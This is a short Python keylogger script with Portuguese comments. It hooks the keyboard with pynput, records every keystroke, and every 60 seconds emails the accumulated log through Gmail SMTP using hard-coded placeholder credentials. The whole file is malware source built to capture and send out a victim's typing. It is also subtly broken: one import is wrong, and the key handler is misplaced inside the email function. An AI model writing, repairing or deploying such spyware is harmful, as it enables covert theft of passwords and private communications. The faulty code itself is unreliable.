from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from email.mime.multipart import MIMEText
from threading import Timer


#configuraçaõ de Email
EMAIL_ORIGEM =  "teste@gmail.com"
EMAIL_DESTINO = "teste@gmail.com"
EMAIL_PASSWORD = "@teste"

def enviar_email():
    global log 
    if log:
        msg = MIMEText(log)
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        msg['Subject'] = "Keylogger Report"
        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, EMAIL_PASSWORD)
            server.send_message(msg)
            server.quit()
            print("Email enviado com sucesso!")
        except Exception as e:
            print(f"Erro ao enviar email: {e}")
        log = ""
        
        # Enviar email a cada 60
        Timer(60, enviar_email).start()  

    def on_press(key):
        global log
        try:
            log += key.char
        except AttributeError:
            if key == keyboard.Key.space:
                log += " "
            elif key == keyboard.Key.enter:
                log += "\n"
            elif key == keyboard.Key.tab:
                log += "\t"
            elif key == keyboard.Key.backspace:
                log += "[BACKSPACE]"
            elif key == keyboard.Key.delete:
                log += "[DELETE]"
            else:
                log += f"[{key}]"

with keyboard.Listener(on_press=on_press) as listener:
    log = ""
    enviar_email()  # Iniciar o envio de email
    listener.join()
    